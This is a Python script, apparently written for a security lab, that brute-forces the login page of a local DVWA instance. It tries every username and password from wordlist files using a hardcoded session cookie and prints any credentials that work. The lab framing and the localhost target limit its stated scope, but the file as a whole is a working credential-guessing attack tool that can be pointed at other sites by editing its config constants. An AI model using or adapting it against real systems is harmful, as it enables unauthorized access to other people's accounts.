#!/usr/bin/env python3
"""
script.py

Versión sin argumentos de línea de comando del script de brute-force
(usa requests). Diseñado para ejecutarse directamente desde la consola sin
necesidad de pasar parámetros.

USO:
  python3 script.py

---
Ajusta las variables en la sección CONFIG arriba si necesitas cambiar rutas,
cookie, puerto, etc. Usa 
  -- Este script solo debe ejecutarse en tu entorno de pruebas (DVWA local).

"""

import requests
import threading
import queue
import time
import sys
from pathlib import Path

# ---------------------------- CONFIG ----------------------------
USERS_FILE = "/home/rafael/labs-cripto/lab2/users.txt"
PWDS_FILE = "/home/rafael/labs-cripto/lab2/2024-197_most_used_passwords.txt"
HOST = "localhost"
PORT = 4280
PATH = "/vulnerabilities/brute/"
PHPSESSID = "ad306179488473326d769f3ab5779a2c"
SECURITY = "low"
THREADS = 1                # fixed to 1 (no -t option)
DELAY = 0.2                # segundos entre intentos por hilo
STOP_ON_SUCCESS = False    # removed -f behavior; do not stop automatically on first success
VERBOSE = True             # equivalente a -V
TIMEOUT = 10.0
FAIL_STRING = "Username and/or password incorrect."  # cadena exacta que aparece cuando falla
# ----------------------------------------------------------------


def read_list_file(path):
    p = Path(path).expanduser()
    if not p.exists():
        raise FileNotFoundError(f"File not found: {p}")
    return [line.strip() for line in p.read_text(encoding='utf-8', errors='ignore').splitlines() if line.strip()]


def worker_thread(thread_id, task_queue, base_url, fail_string, cookie_dict, delay, stop_event, verbose, results, timeout):
    session = requests.Session()
    # set cookies if provided
    if cookie_dict:
        for k, v in cookie_dict.items():
            session.cookies.set(k, v)
    while not stop_event.is_set():
        try:
            user, pwd = task_queue.get(timeout=0.5)
        except queue.Empty:
            return
        try:
            params = {"username": user, "password": pwd, "Login": "Login"}
            r = session.get(base_url, params=params, timeout=timeout)
            url_shown = r.url
            if verbose:
                print(f"[{thread_id}] Trying {user}:{pwd} -> {r.status_code} (len={len(r.text)}) {url_shown}")
            if fail_string not in r.text:
                print(f"\n[+] SUCCESS (thread {thread_id}): {user}:{pwd}")
                results.append((user, pwd, r))
                if STOP_ON_SUCCESS:
                    stop_event.set()
            if delay and delay > 0:
                time.sleep(delay)
        except requests.RequestException as e:
            if verbose:
                print(f"[{thread_id}] Request error for {user}:{pwd} -> {e}")
        finally:
            task_queue.task_done()


def main():
    try:
        users = read_list_file(USERS_FILE)
        pwds = read_list_file(PWDS_FILE)
    except FileNotFoundError as e:
        print(f"[!] {e}")
        sys.exit(1)

    task_q = queue.Queue()
    total = 0
    for u in users:
        for p in pwds:
            task_q.put((u, p))
            total += 1

    path = PATH if PATH.startswith("/") else "/" + PATH
    base_url = f"http://{HOST}:{PORT}{path}"
    cookie_dict = {}
    if PHPSESSID:
        cookie_dict["PHPSESSID"] = PHPSESSID
    if SECURITY:
        cookie_dict["security"] = SECURITY

    print(f"[i] Starting attack against {base_url}")
    print(f"[i] Users: {len(users)} Passwords: {len(pwds)} Total attempts: {total}")
    print(f"[i] Threads: {THREADS} Delay: {DELAY}s Stop on success: {STOP_ON_SUCCESS}")
    print(f"[i] Fail-detection string: '{FAIL_STRING}'")
    print()

    stop_event = threading.Event()
    results = []  # collect successes
    threads = []
    for i in range(THREADS):
        t = threading.Thread(target=worker_thread, args=(
            i+1, task_q, base_url, FAIL_STRING, cookie_dict, DELAY, stop_event, VERBOSE, results, TIMEOUT
        ), daemon=True)
        threads.append(t)
        t.start()

    try:
        while any(t.is_alive() for t in threads):
            if STOP_ON_SUCCESS and stop_event.is_set():
                # clear remaining tasks
                while not task_q.empty():
                    try:
                        task_q.get_nowait()
                        task_q.task_done()
                    except queue.Empty:
                        break
                break
            time.sleep(0.2)
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user. Stopping threads...")
        stop_event.set()
    finally:
        for t in threads:
            t.join(timeout=0.5)

    print("\n[i] Attack finished.")
    if results:
        print("[+] Found credentials:")
        for u,p,r in results:
            print(f"    {u}:{p}  (response len={len(r.text)})")
    else:
        print("[i] No valid credentials found with given lists/parameters.")


if __name__ == "__main__":
    main()
